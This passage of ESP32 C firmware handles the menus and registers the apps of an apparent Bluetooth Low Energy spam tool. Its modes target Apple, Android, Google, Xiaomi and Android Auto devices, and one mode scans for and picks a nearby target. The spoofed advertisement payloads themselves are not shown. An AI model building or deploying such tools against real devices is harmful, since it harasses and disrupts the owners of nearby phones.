    for (int i = 0; i < 100 && s_task; i++) {
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    if (s_task) {
        ESP_LOGW(TAG, "spam task did not stop");
    }
    if (s_ble_ready) {
        ble_gap_adv_stop();
        ble_gap_wl_set(NULL, 0);
        ble_gap_adv_rsp_set_data(NULL, 0);
    }
    s_targeted = false;
    s_target_valid = false;
    s_view = BLE_VIEW_MENU;
}

static void on_event(btn_event_t evt)
{
    if (s_view == BLE_VIEW_MENU) {
        if (s_init_failed) {
            return;
        }
        if (evt == BTN_EVT_UP) {
            s_menu_sel = (s_menu_sel + BLE_MENU_ITEMS - 1) % BLE_MENU_ITEMS;
            draw_menu();
        } else if (evt == BTN_EVT_DOWN) {
            s_menu_sel = (s_menu_sel + 1) % BLE_MENU_ITEMS;
            draw_menu();
        } else if (evt == BTN_EVT_SELECT) {
            if (s_menu_sel == 0) {
                start_spam(BLE_MODE_APPLE, false, NULL);
            } else if (s_menu_sel == 1) {
                start_spam(BLE_MODE_IPHONE, false, NULL);
            } else {
                start_spam(BLE_MODE_FUSED, false, NULL);
            }
        }
        return;
    }

    if (s_view == BLE_VIEW_PICK) {
        int count;
        portENTER_CRITICAL(&s_mux);
        count = s_cand_count;
        portEXIT_CRITICAL(&s_mux);
        if (evt == BTN_EVT_UP && count > 0) {
            s_pick_sel = (s_pick_sel + count - 1) % count;
            draw_pick();
        } else if (evt == BTN_EVT_DOWN && count > 0) {
            s_pick_sel = (s_pick_sel + 1) % count;
            draw_pick();
        } else if (evt == BTN_EVT_SELECT) {
            pick_selected();
        }
        return;
    }

    if (evt == BTN_EVT_SELECT) {
        s_paused = !s_paused;
        s_phase = 0;
        draw_status();
    }
}

static void on_tick(void)
{
    int64_t now_ms = esp_timer_get_time() / 1000;

    if (s_view == BLE_VIEW_MENU) {
        return;
    }
    if (s_view == BLE_VIEW_PICK) {
        if (s_scan_pending && s_ble_ready) {
            begin_scan();
        }
        if (now_ms - s_last_draw_ms >= 200) {
            s_last_draw_ms = now_ms;
            draw_pick();
        }
        return;
    }
    if (now_ms - s_last_draw_ms >= 150) {
        s_last_draw_ms = now_ms;
        s_phase++;
        draw_status();
    }
}

static void android_enter(void)
{
    s_menu_sel = 0;
    s_menu_top = 0;
    s_paused = false;
    s_init_failed = false;
    s_count = 0;
    s_errors = 0;
    s_name[0] = '\0';
    s_phase = 0;
    s_last_draw_ms = 0;
    s_targeted = false;
    s_target_valid = false;
    if (!ble_stack_start()) {
        s_init_failed = true;
    }
    start_spam(BLE_MODE_ANDROID, false, NULL);
}

static void auto_enter(void)
{
    s_menu_sel = 0;
    s_menu_top = 0;
    s_paused = false;
    s_init_failed = false;
    s_count = 0;
    s_errors = 0;
    s_name[0] = '\0';
    s_phase = 0;
    s_last_draw_ms = 0;
    s_targeted = false;
    s_target_valid = false;
    if (!ble_stack_start()) {
        s_init_failed = true;
    }
    start_spam(BLE_MODE_AUTO, false, NULL);
}

static void all_android_enter(void)
{
    s_menu_sel = 0;
    s_menu_top = 0;
    s_paused = false;
    s_init_failed = false;
    s_count = 0;
    s_errors = 0;
    s_name[0] = '\0';
    s_phase = 0;
    s_last_draw_ms = 0;
    s_targeted = false;
    s_target_valid = false;
    if (!ble_stack_start()) {
        s_init_failed = true;
    }
    start_spam(BLE_MODE_ANDROID_ALL, false, NULL);
}

static void google_enter(void)
{
    s_menu_sel = 0;
    s_menu_top = 0;
    s_paused = false;
    s_init_failed = false;
    s_count = 0;
    s_errors = 0;
    s_name[0] = '\0';
    s_phase = 0;
    s_last_draw_ms = 0;
    s_targeted = false;
    s_target_valid = false;
    if (!ble_stack_start()) {
        s_init_failed = true;
    }
    start_spam(BLE_MODE_GOOGLE, false, NULL);
}

static void xiaomi_enter(void)
{
    s_menu_sel = 0;
    s_menu_top = 0;
    s_paused = false;
    s_init_failed = false;
    s_count = 0;
    s_errors = 0;
    s_name[0] = '\0';
    s_phase = 0;
    s_last_draw_ms = 0;
    s_targeted = false;
    s_target_valid = false;
    if (!ble_stack_start()) {
        s_init_failed = true;
    }
    start_spam(BLE_MODE_XIAOMI, false, NULL);
}

static void other_android_enter(void)
{
    ssd1306_clear();
    ui_header("Other Android");
    ui_center(29, "Coming soon");
    ui_footer_back("");
    ssd1306_flush();
}

const app_t app_ble_spam = {
    .name = "Apple Spam",
    .enter = ble_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};

const app_t app_ble_android = {
    .name = "Android Spam",
    .enter = android_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};

const app_t app_ble_auto = {
    .name = "Android Auto",
    .enter = auto_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};

const app_t app_ble_google = {
    .name = "Google",
    .enter = google_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};

const app_t app_ble_xiaomi = {
    .name = "Xiaomi",
    .enter = xiaomi_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};

const app_t app_ble_other = {
    .name = "Other Android",
    .enter = other_android_enter,
};

const app_t app_ble_all_android = {
    .name = "All Androids",
    .enter = all_android_enter,
    .leave = on_leave,
    .event = on_event,
    .tick = on_tick,
};
